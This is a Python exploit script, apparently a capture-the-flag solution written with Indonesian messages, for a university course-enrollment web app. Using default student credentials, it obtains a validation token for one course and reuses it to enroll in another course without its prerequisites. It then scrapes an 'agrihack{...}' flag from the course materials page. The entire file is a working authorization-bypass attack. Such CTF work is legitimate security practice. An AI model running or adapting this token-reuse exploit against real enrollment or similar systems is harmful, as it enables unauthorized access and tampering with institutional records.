import argparse
import http.cookiejar
import json
import urllib.error
import urllib.parse
import urllib.request
import re

ELIGIBLE_COURSE_ID = 219   
TARGET_COURSE_ID = 481     
FLAG_PATH_TEMPLATE = "/matakuliah/{course_id}/materi/praktikum-1"


def build_opener():
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def request(opener, base_url, method, path, data=None, as_json=True):
    url = base_url.rstrip("/") + path
    headers = {}
    body = None

    if data is not None:
        if as_json:
            body = json.dumps(data).encode()
            headers["Content-Type"] = "application/json"
        else:
            body = urllib.parse.urlencode(data).encode()
            headers["Content-Type"] = "application/x-www-form-urlencoded"

    req = urllib.request.Request(url, data=body, headers=headers, method=method)
    try:
        resp = opener.open(req)
        status = resp.status
        raw = resp.read()
    except urllib.error.HTTPError as e:
        status = e.code
        raw = e.read()

    text = raw.decode(errors="replace")
    try:
        parsed = json.loads(text)
    except ValueError:
        parsed = None
    return status, parsed, text


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://localhost:18080", help="Base URL of the target")
    ap.add_argument("--nim", default="23140010", help="Student NIM (username)")
    ap.add_argument("--password", default="Mahasiswa#2026", help="Student password")
    args = ap.parse_args()

    opener = build_opener()

    print(f"[*] Target       : {args.url}")
    print(f"[*] Login sebagai: {args.nim}")

    # 1. Login
    status, _, text = request(
        opener, args.url, "POST", "/login",
        data={"nim": args.nim, "password": args.password}, as_json=False,
    )
    if status not in (200, 302):
        print(f"[!] Login gagal (HTTP {status}). Periksa kredensial.")
        raise SystemExit(1)
    print("[+] Login berhasil.")

    status, data, _ = request(opener, args.url, "GET", f"/api/krs/eligibility?class_id={TARGET_COURSE_ID}")
    print(f"[*] Eligibility utk class_id={TARGET_COURSE_ID}: {data}")
    if data and data.get("eligible"):
        print("[i] Sudah eligible secara sah - tidak perlu exploit, lanjut enroll biasa.")
    else:
        print("[+] Dikonfirmasi: prasyarat belum terpenuhi (sesuai skenario).")

    status, data, _ = request(
        opener, args.url, "POST", "/api/krs/validate",
        data={"class_id": ELIGIBLE_COURSE_ID},
    )
    print(f"[*] POST /api/krs/validate {{class_id: {ELIGIBLE_COURSE_ID}}} -> {data}")
    if not data or not data.get("eligible") or not data.get("validation_id"):
        print("[!] Tidak mendapatkan validation_id yang eligible=true. Cek akun/seed data.")
        raise SystemExit(1)
    validation_id = data["validation_id"]
    print(f"[+] Diperoleh validation_id (untuk course {ELIGIBLE_COURSE_ID}): {validation_id}")

    status, data, _ = request(
        opener, args.url, "POST", "/api/krs/enroll",
        data={"class_id": TARGET_COURSE_ID, "validation_id": validation_id},
    )
    print(f"[*] POST /api/krs/enroll {{class_id: {TARGET_COURSE_ID}, validation_id: {validation_id}}} -> {data}")
    if status != 200 or not data or not data.get("success"):
        print("[!] Enroll gagal - exploit tidak berhasil.")
        raise SystemExit(1)
    print(f"[+] Berhasil terdaftar di course {TARGET_COURSE_ID} tanpa memenuhi prasyarat.")

    path = FLAG_PATH_TEMPLATE.format(course_id=TARGET_COURSE_ID)
    status, _, text = request(opener, args.url, "GET", path)
    match = re.search(r"agrihack\{[^}]*\}", text)
    if not match:
        print(f"[!] Halaman materi diakses (HTTP {status}) tapi flag tidak ditemukan di respons.")
        raise SystemExit(1)

    print()
    print(f"[FLAG] {match.group(0)}")


if __name__ == "__main__":
    main()
